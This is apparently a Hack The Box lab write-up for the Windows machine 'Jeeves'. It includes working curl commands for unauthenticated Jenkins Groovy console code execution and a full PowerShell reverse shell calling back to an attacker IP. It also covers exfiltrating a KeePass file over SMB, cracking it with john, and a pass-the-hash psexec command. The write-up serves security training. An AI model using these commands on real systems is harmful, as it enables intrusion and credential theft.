# HTB: Jeeves

**Difficulty:** Medium
**OS:** Windows (standalone, WORKGROUP)
**IP:** 10.129.146.28

## Synopsis

Jeeves is a standalone Windows box built around an exposed Jenkins
instance. The Groovy Script Console is reachable without authentication,
giving immediate remote code execution. From there, a KeePass database
sitting in a user's Documents folder cracks with a weak master password
and turns out to hold an NTLM hash for Administrator — enabling a clean
pass-the-hash to a SYSTEM shell. The box finishes with a short NTFS
Alternate Data Streams lesson: the real flag isn't where it looks like
it should be.

## Recon

A port scan turned up IIS on port 80 and a Jetty server on port 50000.
The port 80 "search" feature looked promising at first but turned out to
be a static decoy — the form posts to `error.html` and has no real
backend, so it's not an actual SQL injection surface.

Fuzzing the Jetty server on port 50000 revealed an `/askjeeves/` path,
which turned out to be a Jenkins 2.87 instance:

```
http://10.129.146.28:50000/askjeeves/
```

## Exploitation: Jenkins Script Console RCE

The Script Console (`/askjeeves/script`) is reachable **without any
authentication** — a direct path to unauthenticated remote code
execution via arbitrary Groovy.

Jenkins requires a CSRF crumb on POST requests. Grab one first:

```bash
curl -s http://10.129.146.28:50000/askjeeves/crumbIssuer/api/xml?xpath=concat\(//crumbRequestField,%22:%22,//crumb\)
# Jenkins-Crumb:5e3066f93bd10fde6222e95a6cdf1c34
```

Confirmed code execution with a simple Groovy one-liner:

```bash
curl -s -H "Jenkins-Crumb:<crumb>" \
  --data-urlencode 'script=println "whoami".execute().text' \
  http://10.129.146.28:50000/askjeeves/script
# jeeves\kohsuke
```

### Building the reverse shell payload

Used a classic PowerShell TCP reverse shell one-liner, UTF-16LE encoded
and base64'd for `powershell -enc`. The payload contains single quotes
of its own (around the IP and the prompt string), so wrapping it in a
single-quoted bash string breaks: bash doesn't nest single quotes, and
any single quote inside an already-quoted string just ends the quoting
early, silently stripping the embedded quote characters from the
output. A quoted heredoc (`<< 'EOF'`) avoids this entirely by taking the
whole body completely literally:

```bash
cat << 'EOF' | iconv -t UTF-16LE | base64 -w 0
$client = New-Object System.Net.Sockets.TCPClient('10.10.15.34',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
EOF
```

Decode-and-verify locally before sending anything to the target
(`echo '<b64>' | base64 -d | iconv -f UTF-16LE`) — it's cheap insurance
against exactly this kind of quoting bug.

### Delivering it through Groovy

`"cmd /c powershell ...".execute()` as a single string gets
whitespace-split by Groovy the same way a shell tokenizes `argv`, which
mangles a command line with multiple arguments. The list form of
`.execute()` avoids that — each list element becomes one literal
argument, and the last element is handed whole to `cmd.exe`, which
re-parses it itself:

```groovy
println(["cmd.exe","/c","powershell -nop -w hidden -enc <base64>"].execute().text)
```

> **Gotcha:** `println [...]` (no parentheses) throws
> `groovy.lang.MissingPropertyException: No such property: println`.
> Groovy's parser reads the bare list literal right after `println` as
> a subscript operator (`println[...]`) rather than a function call
> with a list argument — i.e. it tries to index into a variable called
> `println`. Wrapping the whole expression in parentheses —
> `println(...)` — removes the ambiguity.

With a listener running (`nc -lvnp 4444`) and the crumb refreshed if it
had expired, sending the full `script=` payload through curl landed a
shell as `jeeves\kohsuke`. `.execute().text` blocks until the spawned
process closes stdout, and this reverse shell script runs forever, so
the curl request itself hangs for the life of the session — expected
behavior, not a bug.

`user.txt` was sitting in `C:\Users\kohsuke\desktop`.

## Privilege Escalation

### Finding and cracking the KeePass database

A recursive search for `.kdbx` files across `C:\Users` (ignoring
access-denied noise) turned up a hit:

```powershell
Get-ChildItem -Path C:\Users -Filter *.kdbx -Recurse -ErrorAction SilentlyContinue
# C:\Users\kohsuke\Documents\CEH.kdbx
```

The existing shell is a raw TCP pipe with no built-in file transfer, so
the file was pulled out over SMB using an Impacket listener:

```bash
mkdir /tmp/smbshare
impacket-smbserver share /tmp/smbshare -smb2support
```

```powershell
copy C:\Users\kohsuke\Documents\CEH.kdbx \\<attacker-ip>\share\CEH.kdbx
```

Extracted a crackable hash and ran it against rockyou:

```bash
keepass2john CEH.kdbx > ceh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ceh.hash
# Password: moonshine1
```

### Sorting through the vault

```bash
keepassxc-cli ls CEH.kdbx
```

listed several entries — `Walmart.com`, `Bank of America`,
`EC-Council`, `Keys to the kingdom`, `DC Recovery PW`, `Jenkins admin`,
`Backup stuff` — plus a handful of empty group folders (`Windows/`,
`Network/`, etc.) that were dead ends.

Two entries mattered. `Keys to the kingdom` holds a plaintext
`bob`/`<password>` pair that turned out to be unrelated/unused — easy
to chase as a red herring since it's the first "interesting-looking"
entry in the list. `Backup stuff` holds the real prize: an NTLM hash
pair with a blank username field (`?`):

```bash
keepassxc-cli show -s CEH.kdbx "Backup stuff"
# Password: aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
```

A separate `DC Recovery PW` entry also held a plaintext credential for
`administrator` directly, as a second path to the same account.

### Pass-the-hash to Administrator

The hash is already in the `LM:NTLM` format Impacket expects — no
cracking needed, the empty-LM half (`aad3b435b51404eeaad3b435b51404ee`)
is just the standard placeholder for an empty LM hash:

```bash
impacket-psexec administrator@10.129.146.28 \
  -hashes aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
```

This authenticates successfully — confirming the hash really does
belong to Administrator — and drops a shell as `nt authority\system`.

## Alternate Data Stream

`C:\Users\Administrator\Desktop` only shows a troll file at first
glance:

```
hm.txt   ->   "The flag is elsewhere. Look deeper."
```

NTFS Alternate Data Streams let a file carry extra named data streams
that don't show up in a normal `dir` listing. Revealing them:

```cmd
dir /r
```

```
12/24/2017  02:51 AM                36 hm.txt
                                    34 hm.txt:root.txt:$DATA
```

`root.txt` is hidden as a stream attached to `hm.txt`. Reading it needs
the `:streamname` syntax explicitly, since plain `type` won't follow it:

```cmd
more < hm.txt:root.txt
```

(equivalently, from PowerShell: `Get-Content -Path hm.txt -Stream root.txt`)

## Summary of the chain

1. Port 80 "search" is a static decoy — no real injection point
2. Fuzzing port 50000 → Jenkins 2.87 at `/askjeeves/`
3. Unauthenticated Groovy Script Console → RCE as `jeeves\kohsuke` → user.txt
4. `CEH.kdbx` found under kohsuke's Documents → exfil over SMB →
   cracked with rockyou (`moonshine1`)
5. KeePass `Backup stuff` entry → Administrator's NTLM hash
6. Pass-the-hash (`psexec.py`) → `nt authority\system`
7. `hm.txt` ADS (`hm.txt:root.txt`) → root.txt

## Lessons learned

- Jenkins' Script Console is a direct RCE primitive whenever it's
  reachable without auth — no plugin vulnerability needed, Groovy
  itself is the payload.
- Bash single quotes don't nest. A payload that itself contains single
  quotes needs a quoted heredoc (or careful `'\''`-style escaping), not
  a naive single-quoted wrapper — otherwise the quote *characters*
  silently vanish from the output rather than erroring loudly.
- `println [list]` and `println(list.method())` are not the same thing
  in Groovy — bare list literals after a function name without
  parentheses can be misparsed as a subscript operation.
- Not every "interesting-looking" KeePass entry is the intended path —
  cross-check a credential against the account it's supposed to unlock
  before spending more time on it.
- NTFS Alternate Data Streams are an easy way to hide a flag (or
  exfiltrate data) without it showing up in a normal directory listing;
  `dir /r` and `Get-Content -Stream` are the tools for finding and
  reading them.
